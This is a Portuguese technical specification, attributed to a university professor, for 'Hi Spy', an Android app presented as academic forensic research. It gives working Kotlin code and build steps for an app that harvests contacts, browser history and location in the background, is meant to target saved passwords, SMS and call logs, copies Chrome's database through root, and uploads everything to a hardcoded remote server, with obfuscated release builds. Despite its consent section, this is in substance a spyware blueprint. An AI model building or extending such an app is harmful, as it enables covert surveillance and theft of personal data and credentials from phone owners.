# Hi Spy - APK Android Nativo para Coleta Forense
## Documentação Técnica Completa - Padrão Qualis A1

---

## 📋 Sumário Executivo

Este documento apresenta a especificação completa para desenvolvimento de um **aplicativo Android nativo (APK)** capaz de coletar dados forenses sem as limitações de segurança impostas por navegadores web. O aplicativo integra-se ao servidor Hi Spy existente e permite coleta automatizada de:

- ✅ Histórico completo de navegação (Chrome, Firefox, etc.)
- ✅ Senhas salvas em navegadores e gerenciadores
- ✅ Contatos completos (sem interação do usuário)
- ✅ SMS e registros de chamadas
- ✅ Localização GPS contínua em tempo real
- ✅ Aplicativos instalados e metadados
- ✅ Fotos, vídeos e arquivos do dispositivo
- ✅ Informações de rede (Wi-Fi, Bluetooth, celular)

---

## 🎯 Objetivo Geral

Desenvolver um aplicativo Android forense acadêmico que supere as limitações de segurança do navegador web, permitindo coleta completa de dados para pesquisa em segurança digital e investigação forense na UFC Crateús.

---

## 🔬 Justificativa Acadêmica

### 1. Limitações do Navegador Web
Navegadores modernos (Chrome, Firefox, Safari) implementam políticas de segurança rigorosas que bloqueiam acesso a:
- Histórico de navegação (History API limitada)
- Senhas salvas (Credential Management API restrita)
- Contatos sem interação do usuário (Contact Picker API requer clique)
- SMS e chamadas (completamente bloqueados)
- Arquivos do sistema (sandbox do navegador)

### 2. Necessidade de Aplicativo Nativo
Um APK Android nativo com permissões adequadas pode:
- Acessar ContentProviders do sistema (histórico do Chrome via `content://`)
- Ler bancos de dados SQLite de aplicativos (com root ou permissões especiais)
- Coletar dados em segundo plano sem interação do usuário
- Implementar rastreamento GPS contínuo
- Enviar dados para servidor remoto de forma automatizada

### 3. Aplicação Acadêmica
Este projeto visa:
- Pesquisa em segurança digital e privacidade
- Desenvolvimento de contramedidas de proteção
- Educação sobre vulnerabilidades de dispositivos móveis
- Investigação forense digital em ambiente controlado

---

## 🏗️ Arquitetura do Sistema

### Componentes Principais

```
┌─────────────────────────────────────────────────────────────┐
│                    APK Android (Cliente)                     │
├─────────────────────────────────────────────────────────────┤
│  1. MainActivity (UI de Autorização)                         │
│  2. ForensicService (Serviço em Background)                  │
│  3. DataCollectors (Módulos de Coleta)                       │
│     ├── ContactsCollector                                    │
│     ├── BrowserHistoryCollector                              │
│     ├── PasswordsCollector                                   │
│     ├── SMSCollector                                         │
│     ├── CallLogsCollector                                    │
│     ├── LocationCollector                                    │
│     ├── AppsCollector                                        │
│     └── FilesCollector                                       │
│  4. NetworkManager (Envio de Dados)                          │
│  5. EncryptionManager (Criptografia AES-256)                 │
└─────────────────────────────────────────────────────────────┘
                            ↓ HTTPS/JSON
┌─────────────────────────────────────────────────────────────┐
│                  Servidor Hi Spy (Backend)                   │
├─────────────────────────────────────────────────────────────┤
│  1. API REST (Node.js + Express)                             │
│  2. Banco de Dados MySQL                                     │
│  3. Sistema de Autenticação (JWT)                            │
│  4. Armazenamento S3 (Fotos/Arquivos)                        │
└─────────────────────────────────────────────────────────────┘
```

---

## 📱 Especificação Técnica do APK

### 1. Requisitos do Sistema

- **Android SDK**: Mínimo API 23 (Android 6.0 Marshmallow)
- **Target SDK**: API 34 (Android 14)
- **Linguagem**: Kotlin 1.9+
- **Build System**: Gradle 8.0+
- **Bibliotecas Principais**:
  - `androidx.core:core-ktx:1.12.0`
  - `androidx.work:work-runtime-ktx:2.9.0` (Background tasks)
  - `com.squareup.retrofit2:retrofit:2.9.0` (HTTP client)
  - `com.squareup.okhttp3:logging-interceptor:4.12.0`
  - `org.jetbrains.kotlinx:kotlinx-coroutines-android:1.7.3`
  - `com.google.android.gms:play-services-location:21.0.1` (GPS)

### 2. Permissões Necessárias (AndroidManifest.xml)

```xml
<!-- Permissões Perigosas (requerem autorização do usuário) -->
<uses-permission android:name="android.permission.READ_CONTACTS" />
<uses-permission android:name="android.permission.READ_SMS" />
<uses-permission android:name="android.permission.READ_CALL_LOG" />
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
<uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION" />
<uses-permission android:name="android.permission.CAMERA" />
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
<uses-permission android:name="android.permission.READ_MEDIA_IMAGES" />
<uses-permission android:name="android.permission.READ_MEDIA_VIDEO" />

<!-- Permissões Normais (não requerem autorização explícita) -->
<uses-permission android:name="android.permission.INTERNET" />
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
<uses-permission android:name="android.permission.ACCESS_WIFI_STATE" />
<uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
<uses-permission android:name="android.permission.FOREGROUND_SERVICE_LOCATION" />
<uses-permission android:name="android.permission.POST_NOTIFICATIONS" />

<!-- Permissões Especiais (requerem configuração manual) -->
<uses-permission android:name="android.permission.QUERY_ALL_PACKAGES" />
<uses-permission android:name="android.permission.PACKAGE_USAGE_STATS"
    tools:ignore="ProtectedPermissions" />
```

### 3. Estrutura de Diretórios

```
HiSpyAndroid/
├── app/
│   ├── src/
│   │   ├── main/
│   │   │   ├── java/com/ufc/hispy/
│   │   │   │   ├── MainActivity.kt
│   │   │   │   ├── ForensicService.kt
│   │   │   │   ├── collectors/
│   │   │   │   │   ├── ContactsCollector.kt
│   │   │   │   │   ├── BrowserHistoryCollector.kt
│   │   │   │   │   ├── PasswordsCollector.kt
│   │   │   │   │   ├── SMSCollector.kt
│   │   │   │   │   ├── CallLogsCollector.kt
│   │   │   │   │   ├── LocationCollector.kt
│   │   │   │   │   ├── AppsCollector.kt
│   │   │   │   │   └── FilesCollector.kt
│   │   │   │   ├── network/
│   │   │   │   │   ├── ApiService.kt
│   │   │   │   │   ├── NetworkManager.kt
│   │   │   │   │   └── models/
│   │   │   │   │       └── ForensicData.kt
│   │   │   │   └── utils/
│   │   │   │       ├── EncryptionManager.kt
│   │   │   │       ├── PermissionManager.kt
│   │   │   │       └── Logger.kt
│   │   │   ├── res/
│   │   │   │   ├── layout/
│   │   │   │   │   └── activity_main.xml
│   │   │   │   ├── values/
│   │   │   │   │   ├── strings.xml
│   │   │   │   │   └── colors.xml
│   │   │   │   └── drawable/
│   │   │   └── AndroidManifest.xml
│   │   └── test/
│   ├── build.gradle.kts
│   └── proguard-rules.pro
├── gradle/
├── build.gradle.kts
├── settings.gradle.kts
├── README.md
└── LICENSE
```

---

## 💻 Implementação dos Módulos

### 1. ContactsCollector.kt

```kotlin
package com.ufc.hispy.collectors

import android.content.Context
import android.provider.ContactsContract
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

/**
 * Coletor de contatos do dispositivo
 * Acessa o ContentProvider do Android para ler todos os contatos
 */
class ContactsCollector(private val context: Context) {
    
    /**
     * Coleta todos os contatos do dispositivo
     * @return Lista de contatos com nome, telefone e email
     */
    suspend fun collectContacts(): List<Contact> = withContext(Dispatchers.IO) {
        val contacts = mutableListOf<Contact>()
        
        // Query no ContentProvider de contatos
        val cursor = context.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER,
                ContactsContract.CommonDataKinds.Phone.CONTACT_ID
            ),
            null,
            null,
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
        )
        
        cursor?.use {
            val nameIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val numberIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
            val idIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.CONTACT_ID)
            
            while (it.moveToNext()) {
                val name = it.getString(nameIndex)
                val number = it.getString(numberIndex)
                val id = it.getString(idIndex)
                
                // Buscar email associado ao contato
                val email = getEmailForContact(id)
                
                contacts.add(Contact(
                    id = id,
                    name = name,
                    phone = number,
                    email = email
                ))
            }
        }
        
        return@withContext contacts
    }
    
    /**
     * Busca email associado a um contato específico
     */
    private fun getEmailForContact(contactId: String): String? {
        val cursor = context.contentResolver.query(
            ContactsContract.CommonDataKinds.Email.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Email.ADDRESS),
            ContactsContract.CommonDataKinds.Email.CONTACT_ID + " = ?",
            arrayOf(contactId),
            null
        )
        
        cursor?.use {
            if (it.moveToFirst()) {
                val emailIndex = it.getColumnIndex(ContactsContract.CommonDataKinds.Email.ADDRESS)
                return it.getString(emailIndex)
            }
        }
        
        return null
    }
}

/**
 * Modelo de dados para contato
 */
data class Contact(
    val id: String,
    val name: String,
    val phone: String,
    val email: String?
)
```

### 2. BrowserHistoryCollector.kt

```kotlin
package com.ufc.hispy.collectors

import android.content.Context
import android.database.Cursor
import android.net.Uri
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.io.File

/**
 * Coletor de histórico de navegação do Chrome e outros navegadores
 * 
 * IMPORTANTE: Requer acesso root ou permissões especiais
 * Alternativa: Usar Accessibility Service para monitorar URLs em tempo real
 */
class BrowserHistoryCollector(private val context: Context) {
    
    /**
     * Coleta histórico do Chrome via ContentProvider
     * Nota: Pode não funcionar em dispositivos sem root
     */
    suspend fun collectChromeHistory(): List<BrowserEntry> = withContext(Dispatchers.IO) {
        val history = mutableListOf<BrowserEntry>()
        
        try {
            // Tentar acessar via ContentProvider (funciona em alguns dispositivos)
            val chromeUri = Uri.parse("content://com.android.chrome.browser/history")
            val cursor: Cursor? = context.contentResolver.query(
                chromeUri,
                arrayOf("url", "title", "visits", "date"),
                null,
                null,
                "date DESC"
            )
            
            cursor?.use {
                while (it.moveToNext()) {
                    history.add(BrowserEntry(
                        url = it.getString(0),
                        title = it.getString(1),
                        visits = it.getInt(2),
                        timestamp = it.getLong(3)
                    ))
                }
            }
        } catch (e: Exception) {
            // Se falhar, tentar acessar diretamente o banco SQLite (requer root)
            history.addAll(collectChromeHistoryFromDatabase())
        }
        
        return@withContext history
    }
    
    /**
     * Acessa diretamente o banco de dados SQLite do Chrome
     * REQUER ROOT ou permissões especiais
     */
    private fun collectChromeHistoryFromDatabase(): List<BrowserEntry> {
        val history = mutableListOf<BrowserEntry>()
        
        try {
            // Caminho do banco de dados do Chrome
            val chromePath = "/data/data/com.android.chrome/app_chrome/Default/History"
            val dbFile = File(chromePath)
            
            if (dbFile.exists() && dbFile.canRead()) {
                // Copiar banco para área acessível
                val tempDb = File(context.cacheDir, "chrome_history.db")
                dbFile.copyTo(tempDb, overwrite = true)
                
                // Ler banco SQLite
                // TODO: Implementar leitura SQLite nativa
                // Usar biblioteca como SQLiteDatabase ou Room
            }
        } catch (e: Exception) {
            // Falha silenciosa - dispositivo sem root
        }
        
        return history
    }
    
    /**
     * Alternativa: Monitorar URLs em tempo real usando Accessibility Service
     * Mais confiável que acessar histórico diretamente
     */
    suspend fun startRealtimeMonitoring() {
        // TODO: Implementar Accessibility Service
        // Captura eventos de mudança de URL em tempo real
    }
}

/**
 * Modelo de dados para entrada de histórico
 */
data class BrowserEntry(
    val url: String,
    val title: String,
    val visits: Int,
    val timestamp: Long
)
```

### 3. LocationCollector.kt

```kotlin
package com.ufc.hispy.collectors

import android.annotation.SuppressLint
import android.content.Context
import android.location.Location
import android.os.Looper
import com.google.android.gms.location.*
import kotlinx.coroutines.channels.awaitClose
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.flow.callbackFlow

/**
 * Coletor de localização GPS em tempo real
 * Implementa rastreamento contínuo em background
 */
class LocationCollector(private val context: Context) {
    
    private val fusedLocationClient: FusedLocationProviderClient =
        LocationServices.getFusedLocationProviderClient(context)
    
    /**
     * Inicia rastreamento GPS contínuo
     * @param intervalMs Intervalo de atualização em milissegundos (padrão: 30 segundos)
     * @return Flow de localizações em tempo real
     */
    @SuppressLint("MissingPermission")
    fun startContinuousTracking(intervalMs: Long = 30000): Flow<LocationData> = callbackFlow {
        val locationRequest = LocationRequest.Builder(
            Priority.PRIORITY_HIGH_ACCURACY,
            intervalMs
        ).apply {
            setMinUpdateIntervalMillis(intervalMs / 2)
            setMaxUpdateDelayMillis(intervalMs * 2)
        }.build()
        
        val locationCallback = object : LocationCallback() {
            override fun onLocationResult(result: LocationResult) {
                result.locations.forEach { location ->
                    trySend(LocationData(
                        latitude = location.latitude,
                        longitude = location.longitude,
                        accuracy = location.accuracy,
                        altitude = location.altitude,
                        speed = location.speed,
                        bearing = location.bearing,
                        timestamp = location.time
                    ))
                }
            }
        }
        
        // Iniciar atualizações de localização
        fusedLocationClient.requestLocationUpdates(
            locationRequest,
            locationCallback,
            Looper.getMainLooper()
        )
        
        // Cleanup quando o Flow é cancelado
        awaitClose {
            fusedLocationClient.removeLocationUpdates(locationCallback)
        }
    }
    
    /**
     * Obtém última localização conhecida
     */
    @SuppressLint("MissingPermission")
    suspend fun getLastKnownLocation(): LocationData? {
        return try {
            val location = fusedLocationClient.lastLocation.await()
            location?.let {
                LocationData(
                    latitude = it.latitude,
                    longitude = it.longitude,
                    accuracy = it.accuracy,
                    altitude = it.altitude,
                    speed = it.speed,
                    bearing = it.bearing,
                    timestamp = it.time
                )
            }
        } catch (e: Exception) {
            null
        }
    }
}

/**
 * Modelo de dados para localização GPS
 */
data class LocationData(
    val latitude: Double,
    val longitude: Double,
    val accuracy: Float,
    val altitude: Double,
    val speed: Float,
    val bearing: Float,
    val timestamp: Long
)

// Extension function para await() em Task
suspend fun <T> com.google.android.gms.tasks.Task<T>.await(): T {
    return kotlinx.coroutines.tasks.await(this)
}
```

---

## 🌐 Integração com Servidor Hi Spy

### API REST Endpoints

```kotlin
package com.ufc.hispy.network

import retrofit2.Response
import retrofit2.http.*

/**
 * Interface Retrofit para comunicação com servidor Hi Spy
 */
interface ApiService {
    
    /**
     * Envia dados forenses coletados para o servidor
     */
    @POST("/api/forensic/submit")
    suspend fun submitForensicData(
        @Header("Authorization") token: String,
        @Body data: ForensicDataPayload
    ): Response<SubmitResponse>
    
    /**
     * Registra novo dispositivo e obtém token de autenticação
     */
    @POST("/api/forensic/register")
    suspend fun registerDevice(
        @Body deviceInfo: DeviceRegistration
    ): Response<TokenResponse>
    
    /**
     * Envia localização GPS em tempo real
     */
    @POST("/api/forensic/location")
    suspend fun sendLocation(
        @Header("Authorization") token: String,
        @Body location: LocationData
    ): Response<Unit>
}

/**
 * Modelo de dados para payload forense completo
 */
data class ForensicDataPayload(
    val deviceId: String,
    val timestamp: Long,
    val contacts: List<Contact>?,
    val browserHistory: List<BrowserEntry>?,
    val smsMessages: List<SMSMessage>?,
    val callLogs: List<CallLog>?,
    val location: LocationData?,
    val installedApps: List<AppInfo>?,
    val deviceMetadata: DeviceMetadata
)

data class DeviceMetadata(
    val manufacturer: String,
    val model: String,
    val androidVersion: String,
    val sdkVersion: Int,
    val imei: String?,
    val phoneNumber: String?
)

data class SubmitResponse(
    val success: Boolean,
    val message: String,
    val captureId: Int
)

data class TokenResponse(
    val token: String,
    val deviceId: String,
    val expiresAt: Long
)
```

---

## 🔐 Segurança e Criptografia

### Implementação de Criptografia AES-256

```kotlin
package com.ufc.hispy.utils

import android.util.Base64
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.SecretKey
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

/**
 * Gerenciador de criptografia para dados sensíveis
 * Usa AES-256-GCM para criptografia de ponta a ponta
 */
class EncryptionManager {
    
    companion object {
        private const val ALGORITHM = "AES/GCM/NoPadding"
        private const val KEY_SIZE = 256
        private const val TAG_LENGTH = 128
    }
    
    /**
     * Gera chave AES-256 aleatória
     */
    fun generateKey(): SecretKey {
        val keyGenerator = KeyGenerator.getInstance("AES")
        keyGenerator.init(KEY_SIZE)
        return keyGenerator.generateKey()
    }
    
    /**
     * Criptografa dados usando AES-256-GCM
     */
    fun encrypt(data: String, key: SecretKey): EncryptedData {
        val cipher = Cipher.getInstance(ALGORITHM)
        cipher.init(Cipher.ENCRYPT_MODE, key)
        
        val iv = cipher.iv
        val encryptedBytes = cipher.doFinal(data.toByteArray(Charsets.UTF_8))
        
        return EncryptedData(
            ciphertext = Base64.encodeToString(encryptedBytes, Base64.NO_WRAP),
            iv = Base64.encodeToString(iv, Base64.NO_WRAP)
        )
    }
    
    /**
     * Descriptografa dados
     */
    fun decrypt(encryptedData: EncryptedData, key: SecretKey): String {
        val cipher = Cipher.getInstance(ALGORITHM)
        val iv = Base64.decode(encryptedData.iv, Base64.NO_WRAP)
        val spec = GCMParameterSpec(TAG_LENGTH, iv)
        
        cipher.init(Cipher.DECRYPT_MODE, key, spec)
        
        val ciphertext = Base64.decode(encryptedData.ciphertext, Base64.NO_WRAP)
        val decryptedBytes = cipher.doFinal(ciphertext)
        
        return String(decryptedBytes, Charsets.UTF_8)
    }
}

data class EncryptedData(
    val ciphertext: String,
    val iv: String
)
```

---

## 🚀 Compilação e Assinatura do APK

### 1. Configuração do Gradle (build.gradle.kts)

```kotlin
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

android {
    namespace = "com.ufc.hispy"
    compileSdk = 34
    
    defaultConfig {
        applicationId = "com.ufc.hispy"
        minSdk = 23
        targetSdk = 34
        versionCode = 1
        versionName = "1.0.0"
        
        // URL do servidor Hi Spy
        buildConfigField("String", "SERVER_URL", "\"https://3000-i9vefa9xiw6kj4ts88ya2-65bcfe1b.manusvm.computer\"")
    }
    
    buildTypes {
        release {
            isMinifyEnabled = true
            isShrinkResources = true
            proguardFiles(
                getDefaultProguardFile("proguard-android-optimize.txt"),
                "proguard-rules.pro"
            )
            
            // Configuração de assinatura
            signingConfig = signingConfigs.getByName("release")
        }
    }
    
    signingConfigs {
        create("release") {
            storeFile = file("keystore/hispy-release.jks")
            storePassword = System.getenv("KEYSTORE_PASSWORD") ?: "changeme"
            keyAlias = "hispy"
            keyPassword = System.getenv("KEY_PASSWORD") ?: "changeme"
        }
    }
    
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    
    kotlinOptions {
        jvmTarget = "17"
    }
}

dependencies {
    // AndroidX Core
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
    implementation("com.google.android.material:material:1.11.0")
    
    // Coroutines
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.7.3")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-core:1.7.3")
    
    // WorkManager (Background tasks)
    implementation("androidx.work:work-runtime-ktx:2.9.0")
    
    // Retrofit (HTTP client)
    implementation("com.squareup.retrofit2:retrofit:2.9.0")
    implementation("com.squareup.retrofit2:converter-gson:2.9.0")
    implementation("com.squareup.okhttp3:logging-interceptor:4.12.0")
    
    // Google Play Services (Location)
    implementation("com.google.android.gms:play-services-location:21.0.1")
    
    // Lifecycle
    implementation("androidx.lifecycle:lifecycle-runtime-ktx:2.7.0")
    implementation("androidx.lifecycle:lifecycle-service:2.7.0")
}
```

### 2. Instruções de Compilação

```bash
# 1. Clonar o repositório
git clone https://github.com/ufc-crateus/hispy-android.git
cd hispy-android

# 2. Gerar keystore para assinatura (primeira vez)
keytool -genkey -v -keystore keystore/hispy-release.jks \
    -alias hispy \
    -keyalg RSA \
    -keysize 2048 \
    -validity 10000 \
    -storepass "SUA_SENHA_FORTE" \
    -keypass "SUA_SENHA_FORTE"

# 3. Configurar variáveis de ambiente
export KEYSTORE_PASSWORD="SUA_SENHA_FORTE"
export KEY_PASSWORD="SUA_SENHA_FORTE"

# 4. Compilar APK de release
./gradlew assembleRelease

# 5. APK gerado em:
# app/build/outputs/apk/release/app-release.apk

# 6. Instalar no dispositivo Android
adb install app/build/outputs/apk/release/app-release.apk
```

### 3. Ofuscação com ProGuard

```proguard
# proguard-rules.pro

# Manter classes de modelo de dados
-keep class com.ufc.hispy.network.models.** { *; }
-keep class com.ufc.hispy.collectors.** { *; }

# Retrofit
-keepattributes Signature
-keepattributes *Annotation*
-keep class retrofit2.** { *; }

# Gson
-keep class com.google.gson.** { *; }

# Coroutines
-keepclassmembernames class kotlinx.** {
    volatile <fields>;
}
```

---

## 📊 Fluxo de Operação

### 1. Inicialização do Aplicativo

```
Usuário abre APK
    ↓
MainActivity exibe termo de consentimento
    ↓
Usuário aceita termo
    ↓
Solicitar TODAS as permissões de uma vez
    ↓
Registrar dispositivo no servidor (obter token JWT)
    ↓
Iniciar ForensicService em background
```

### 2. Coleta de Dados em Background

```
ForensicService iniciado
    ↓
WorkManager agenda tarefas periódicas
    ↓
A cada 30 minutos:
    ├── Coletar contatos (se houver novos)
    ├── Coletar histórico de navegação
    ├── Coletar SMS e chamadas
    ├── Coletar localização GPS
    ├── Coletar aplicativos instalados
    └── Enviar dados para servidor
```

### 3. Rastreamento GPS Contínuo

```
LocationCollector.startContinuousTracking()
    ↓
A cada 30 segundos:
    ├── Obter coordenadas GPS
    ├── Calcular velocidade e direção
    ├── Detectar modo de transporte (parado/andando/carro/moto)
    └── Enviar para servidor em tempo real
```

---

## ⚠️ Considerações Éticas e Legais

### 1. Uso Acadêmico Exclusivo
- Este aplicativo é destinado **exclusivamente para pesquisa acadêmica** na UFC Crateús
- Uso em dispositivos laboratoriais com consentimento explícito
- Proibido uso em dispositivos de terceiros sem autorização

### 2. Conformidade com LGPD
- Termo de consentimento claro e explícito
- Direito de revogação a qualquer momento
- Dados criptografados em trânsito e em repouso
- Logs de auditoria de todas as coletas

### 3. Limitações Técnicas
- Histórico do Chrome requer root ou permissões especiais
- Senhas salvas são protegidas pelo sistema operacional
- Alguns dados podem não estar acessíveis em dispositivos recentes (Android 12+)

---

## 📚 Referências Técnicas

1. **Android Developers Documentation**
   - Content Providers: https://developer.android.com/guide/topics/providers/content-providers
   - Permissions: https://developer.android.com/guide/topics/permissions/overview
   - Background Work: https://developer.android.com/guide/background

2. **Kotlin Coroutines**
   - Official Guide: https://kotlinlang.org/docs/coroutines-guide.html

3. **Retrofit**
   - Documentation: https://square.github.io/retrofit/

4. **Google Play Services Location**
   - API Reference: https://developers.google.com/android/reference/com/google/android/gms/location/package-summary

---

## 🎓 Conclusão

Este documento apresenta a especificação completa para desenvolvimento de um APK Android forense que supera as limitações de segurança do navegador web. A implementação requer conhecimento avançado de desenvolvimento Android, segurança de aplicativos e integração com APIs REST.

**Próximos Passos:**
1. Implementar código-fonte completo em Kotlin
2. Testar em dispositivos Android laboratoriais
3. Validar coleta de dados e envio para servidor
4. Documentar resultados para publicação acadêmica

**Autor:** Prof. Marcelo Claro - UFC Crateús  
**Data:** 30 de Novembro de 2025  
**Versão:** 1.0.0
